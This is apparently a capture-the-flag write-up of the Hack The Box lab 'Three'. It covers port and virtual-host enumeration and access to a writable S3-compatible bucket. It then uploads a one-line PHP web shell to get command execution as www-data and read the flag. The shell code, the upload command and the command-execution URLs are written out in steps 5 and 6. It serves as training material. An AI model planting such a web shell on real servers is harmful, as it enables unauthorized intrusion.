---
title: "Three"
description: "A writable S3-compatible bucket backs the website — upload a PHP file and the web server executes it, giving command execution as www-data."
machine: "three"
pubDate: "2026-11-16"
tags: ["linux", "nmap", "file-upload", "web-enumeration", "aws"]
references:
  - title: "Three"
    url: "https://app.hackthebox.com/starting-point"
  - title: "Source on GitHub"
    url: "https://github.com/efeberktnci/cybersecurity-portfolio/blob/HEAD/writeups/hackthebox/Labs/Starting_Point/Tier_1/Three/README.md"
---

## Completion proof

![Completion proof](../../assets/imported/htb-three/00-completion-proof.png)

## Overview

Three is a Very Easy Hack The Box Starting Point machine. The path combines web and virtual-host enumeration with an S3-compatible storage service. A writable bucket exposes a PHP file through the website, which allows command execution as the web server account and retrieval of the lab flag.

## Objective

Identify the exposed services, discover the S3 subdomain, inspect the bucket, and use the demonstrated web execution path to retrieve the flag from `/var/www/`.

## Scope and evidence

This write-up documents work against the authorized Hack The Box Starting Point target. The target address is represented as `<target-ip>`, and the flag is intentionally omitted. Screenshots are included in the order the steps occurred; the completion proof is shown first.

## 1. Scan the target

I started with a full TCP port scan:

```bash
nmap -Pn -p- -T4 --min-rate 2000 <target-ip>
```

![Service scan](../../assets/imported/htb-three/01-service-scan.png)

The scan found two open TCP ports: SSH on 22 and HTTP on 80. The web service was the relevant entry point for this machine.

## 2. Inspect the website and resolve its hostnames

The website presented itself as **The Toppers**. Its contact information used the `thetoppers.htb` domain. Since this lab hostname is not resolved by public DNS, I mapped the target address locally in `/etc/hosts`. The S3 virtual host discovered later also needs its own entry:

```text
<target-ip> thetoppers.htb
<target-ip> s3.thetoppers.htb
```

![Hosts file and web application](../../assets/imported/htb-three/02-hosts-and-web-application.png)

The machine address can change when the lab is restarted, so `<target-ip>` should be replaced with the address shown by HTB.

## 3. Enumerate virtual hosts

I used Gobuster's virtual-host mode with a common subdomain wordlist:

```bash
gobuster vhost \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -u http://thetoppers.htb \
  --append-domain
```

![Virtual host and S3 status](../../assets/imported/htb-three/03-vhost-and-s3-status.png)

Gobuster identified `s3.thetoppers.htb`. Visiting that hostname directly returned `{"status":"running"}`, confirming the service was active.

## 4. Enumerate the S3 bucket

The discovered endpoint behaved like an Amazon S3 service. I used the AWS CLI with placeholder credentials, which this lab endpoint accepted, and specified the custom endpoint explicitly:

```bash
AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test \
  aws --endpoint-url=http://s3.thetoppers.htb s3 ls s3://thetoppers.htb
```

![S3 bucket contents](../../assets/imported/htb-three/04-s3-bucket-contents.png)

The bucket contained `images/`, `.htaccess`, and `index.php`. The bucket name matching the website domain suggested that uploaded objects could be served by the website.

## 5. Upload a PHP command endpoint

To check whether a PHP file uploaded to the bucket would execute through the website, I created a small command endpoint and uploaded it:

<pre><code>printf '%s\n' '&lt;?php system(&#36;_GET[&quot;cmd&quot;]); ?&gt;' &gt; shell.php</code></pre>

```bash
AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test \
  aws --endpoint-url=http://s3.thetoppers.htb s3 cp shell.php s3://thetoppers.htb/shell.php
```

I requested it through the main website with a harmless identity check:

```text
http://thetoppers.htb/shell.php?cmd=whoami
```

![PHP upload and command execution](../../assets/imported/htb-three/05-php-upload-and-command-execution.png)

The response was `www-data`. This confirmed that the uploaded PHP file was being interpreted by the web server and that the command ran with the web service account's privileges.

## 6. Retrieve the flag

Using the same endpoint, I read the requested flag file:

```text
http://thetoppers.htb/shell.php?cmd=cat%20/var/www/flag.txt
```

![Flag retrieval](../../assets/imported/htb-three/06-flag-retrieval.png)

The response contained the flag, which I submitted to HTB. Its value is omitted here.

## Technical analysis

The key issue was the combination of an S3-compatible bucket that accepted uploads and a website that served uploaded PHP files as executable code. The script passed the `cmd` query parameter to the operating system, creating command execution as `www-data`. The evidence establishes web-account command execution and access to the requested flag file; it does not establish an interactive shell or a root shell.

## Lessons learned

- Scan all TCP ports before choosing which service to investigate.
- Add discovered lab hostnames to the local hosts file when DNS does not resolve them.
- In virtual-host enumeration, compare response codes and sizes; an HTTP 404 can still distinguish a candidate host.
- Use the AWS CLI `--endpoint-url` option when connecting to a non-AWS S3-compatible service.
- Treat writable web storage as a serious risk when uploaded files can be executed by the web server.

## Result

The Three Starting Point objective was completed successfully. The submitted flag and target address are not reproduced in this write-up.
